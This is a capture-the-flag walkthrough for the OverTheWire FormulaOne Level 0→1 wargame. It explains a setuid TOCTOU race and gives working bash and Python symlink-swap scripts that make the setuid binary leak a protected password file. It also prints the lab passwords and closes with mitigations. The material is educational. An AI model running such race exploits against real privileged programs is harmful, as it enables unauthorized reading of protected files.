---
title: "OverTheWire FormulaOne — Level 0 → 1"
description: "A step by step tutorial for OverTheWire FormulaOne Level 0 → 1."
pubDate: "2025-08-14"
slug: "overTheWire-FormulaOne-Level-0-to-1"
category: "Pwn"
series: "formulaone"
seriesOrder: 1
difficulty: "Advanced"
tags: ["overthewire", "pwn", "suid", "sockets", "automation", "ssh"]
officialUrl: "https://overthewire.org/wargames/formulaone/formulaone1.html"
comments: true
readingTime: 5
---

## Login

We’ll start as **formulaone0** on the FormulaOne host.

```bash
ssh formulaone0@formulaone.labs.overthewire.org -p 2232
```

> At the time of writing I used the password from Level 0:
>
> `2w9lMSElHLSu6PigGsugLYdKiLV9BH84`
>
> (Passwords may rotate on the server—if yours differs, retrieve it using the Level 0 method.)

Once in, list the challenge directory:

```bash
ls -la /formulaone/
```

You should see binaries and sources like `formulaone1` and `formulaone1.c`.


---

## Task

Read the **password for user `formulaone1`** by exploiting the provided Level-1 program.

---

## A little bit of Theory

**Setuid (`s`) bit.**
`ls -l /formulaone/formulaone1` shows `-rwsr-x---`. When the Linux kernel executes a binary with the setuid (`S_ISUID`) bit set via `execve(2)`, it keeps your **real UID (`RUID`)** as `formulaone0` while setting the process's **effective UID (`EUID`)** and **saved set-user-ID (`SUID`)** to the file owner, `formulaone1`. Normal kernel permission checks for file opens (`open(2)`) use the `EUID`.

**TOCTOU (Time-of-Check vs Time-of-Use).**
If a program **checks** your permission on a path (e.g., `access(path, R_OK)`) and later **uses** that path (e.g., `open(path, O_RDONLY)`), there’s a window to **swap** what the path points to (via a symlink), tricking it into opening a file you normally can’t read. Specifically, `access(2)` evaluates permissions against the **real** UID (`formulaone0`), whereas `open(2)` evaluates permissions against the **effective** UID (`formulaone1`). Because the kernel releases path-lookup locks between those two syscalls, both calls walk directory entries (`dentry` cache) and resolve symlinks independently:

```
[formulaone1 process (EUID=formulaone1)]          [Attacker swapper]
  1. access(SYMLINK, R_OK)
     └─► VFS resolves SYMLINK ─► my_file (owned by formulaone0) ─► OK!
  2. printf("Contents:\n")   <── user-space stdio / write() syscall widens window
                                                   ln -sf /etc/formulaone_pass/formulaone1 SYMLINK
  3. open(SYMLINK, O_RDONLY)
     └─► VFS re-walks SYMLINK ─► target password file (checked with EUID=formulaone1) ─► FD opened!
```

Because memory-corruption defenses like ASLR, NX, stack canaries, and RELRO protect control-flow integrity rather than filesystem state, they have no effect on this race.

**Symlink swap.**
We’ll rapidly toggle a symlink between a benign file we can read and the **real password file**—aiming right between the program’s permission check and its open call.

---

## Code Reading

Open the source:

```bash
sed -n '1,200p' /formulaone/formulaone1.c
```

Key parts:

```c
if (access(argv[1], R_OK) < 0) return 1;   // check read access as *our* user
printf("Contents:\n");
int f = open(argv[1], O_RDONLY);           // then open the same path
if (f < 0) return 1;

while (read(f, &c, 1)) write(1, &c, 1);    // print contents
```

This behaves like a mini-`cat`: it **checks** you can read a file, then **opens** and prints it. Because it’s setuid, the **open** will run with `formulaone1`’s privileges—**if** we swap the target between the check and the open. Notice also that `printf("Contents:\n");` sits directly between `access()` and `open()`. When stdout is redirected to a file or pipe, glibc buffers `"Contents:\n"` until exit or flush, whereas on a terminal (line-buffered) it immediately issues a `write(1, ...)` syscall—either way, the extra instructions and syscall overhead widen the race window slightly.

**Inspection note (`stat` vs `strace` on SUID binaries):** You can verify the permission bits and owner with `stat /formulaone/formulaone1` or check imported libc calls (`access`, `open`) via `nm -D /formulaone/formulaone1` or `objdump -T /formulaone/formulaone1` if the binary is readable (`-rwsr-x---` allows group `formulaone0` to read and execute). Be careful with `strace` or `gdb`, though: when an unprivileged user attaches `ptrace` (`strace ./target`) to a setuid binary, the Linux kernel intentionally **ignores the SUID bit** so you cannot debug your way into elevated privileges. To trace the exact syscall timing with `strace`, compile a non-SUID local copy from `formulaone1.c`.

---

## Solution

### 1) Prepare paths

```bash
# Work safely in /tmp
WORKDIR=$(mktemp -d)
cd "$WORKDIR"

# Files and targets
SYMLINK="$WORKDIR/exploit_symlink"
MY_FILE="$WORKDIR/my_file"
TARGET="/etc/formulaone_pass/formulaone1"
VULN="/formulaone/formulaone1"
OUT="$WORKDIR/out.txt"

# A benign file we can read
echo "hello from $USER" > "$MY_FILE"

# Start with our readable file
ln -sf "$MY_FILE" "$SYMLINK"
```

### 2) Race the check with a fast symlink swapper

```bash
# Rapidly swap where the symlink points (tiny sleep to yield CPU)
while true; do
  ln -sf "$MY_FILE" "$SYMLINK"
  ln -sf "$TARGET"  "$SYMLINK"
  sleep 0.0005
done &
SWAP_PID=$!
```

> If your shell doesn’t support sub-millisecond sleeps, try `sleep 0.001` or replace the line with:
>
> ```bash
> python3 - <<'PY'
> import os, time, sys
> symlink, myf, tgt = sys.argv[1], sys.argv[2], sys.argv[3]
> while True:
>     os.system(f"ln -sf {myf} {symlink}")
>     os.system(f"ln -sf {tgt} {symlink}")
>     time.sleep(0.0005)
> PY "$SYMLINK" "$MY_FILE" "$TARGET" &
> ```

### 3) Hammer the vulnerable binary and detect a leak

```bash
# Loop until the output looks like a password (alnum, length ≥12)
while true; do
  "$VULN" "$SYMLINK" > "$OUT" 2>/dev/null
  PASS=$(grep -oE '\b[a-zA-Z0-9]{12,64}\b' "$OUT" | head -1)
  if [ -n "$PASS" ]; then
    echo "Password found: $PASS"
    echo "Contents:"
    cat "$OUT"
    break
  fi
done

# Stop the swapper
kill "$SWAP_PID" 2>/dev/null
```

Typical success output:

> At the time of writing, the leaked password was:
>
> **`WUJPXwIoiBhedmDZceQ5DAUMq0JeI0eU`**
>
> (This changes occasionally—your result may differ.)

### 4) Move on to Level 1

```bash
ssh formulaone1@formulaone.labs.overthewire.org -p 2232
# password: <the string you found>
```

---

## Troubleshooting

* **No password after \~5–10s:** Increase the delay slightly (`sleep 0.001`) or run both loops longer. The race window is small and timing-dependent.
* **Permission denied running the binary:** Ensure you’re **logged in as `formulaone0`** and executing `/formulaone/formulaone1`.
* **Regex never matches:** Inspect `$OUT` to confirm you’re actually printing something; your symlink may not be swapping fast enough.

---

## Why modern Linux & secure coding neutralize TOCTOU

At the OS level, modern Linux kernels enable `fs.protected_symlinks=1` by default, which stops a process from following symlinks inside world-writable sticky directories like `/tmp` when the symlink owner differs from the directory owner and the follower. That blocks naive `/tmp/symlink` attacks placed directly in `/tmp`, though placing the symlink inside an attacker-owned subdirectory (`mktemp -d`) still passes the directory-ownership rule—so the kernel mitigation alone is not a complete fix for privileged path-opening bugs.

In C, the secure pattern is to **never check a pathname and then reopen that pathname**:

1. **Avoid `access()` entirely for authorization:** Temporarily drop privileges with `seteuid(getuid())` before calling `open()` (and restore afterward), so the kernel performs a single atomic permission check at `open()` time under the caller's real identity.
2. **Operate on file descriptors, not paths:** Once a file is opened (optionally with `O_NOFOLLOW` if symlinks must be rejected), use `fstat(fd, &st)` on the open descriptor instead of `stat(path, &st)`, and use `openat(dirfd, ...)` with `O_DIRECTORY` when traversing untrusted directories. Because an open file descriptor is bound to a specific inode in the kernel, swapping a symlink afterward cannot redirect it.

---

**Congrats 🎉** You exploited a classic **TOCTOU** race with a **setuid** binary and recovered the Level-1 password. On to the next!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

